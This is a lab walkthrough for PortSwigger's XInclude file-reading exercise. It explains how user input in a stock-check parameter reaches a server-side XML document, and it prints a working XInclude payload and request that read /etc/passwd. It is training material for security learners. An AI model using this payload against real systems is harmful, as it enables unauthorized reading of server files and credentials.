---
title: "File Reading with XInclude | PortSwigger"
description: >-
  File Reading with XInclude notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# File Reading with XInclude

### Exploiting XInclude to Retrieve Files

{% embed URL="https://portswigger.net/web-security/XXE/lab-xinclude-attack" %}

The lab has a **Check stock** feature that inserts the input provided by the user into a server-side XML document, then the scan. You do not control the entire XML document, so it is impossible to define a DTD for a classic XXE.

Use **XInclude** to recover the content of the **/etc/passwd** file by injecting an XInclude inclusion that will be resolved by the server-side parser.

* Settings initially sent: `productId=1&storeId=1`.

```php
productId=1&storeId=1
```

* Check: the value of `productId` is reinstated and analyzed by the server. For example `productId=test&storeId=1` is interpreted and reflected.

```
productId=test&storeId=1
```

<figure><img src="../../.gitbook/assets/{235A9544-6E3B-4CD1-BB05-A2504926ACEB}.png" alt=""><figcaption></figcaption></figure>

{% embed URL="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection#xinclude-attacks" %}

Injection of an XInclude inclusion into `productId` to force the playback of a local file.

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```

Example parameter sent:

```xml
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>&storeId=1
```

The parser interprets the XInclude inclusion and integrates `/etc/passwd` content into the analyzed document — the value provided in `productId` is processed and the file is read.

<figure><img src="../../.gitbook/assets/{892DA09C-F2B4-4560-AFF3-1797CF9AA322}.png" alt=""><figcaption></figcaption></figure>
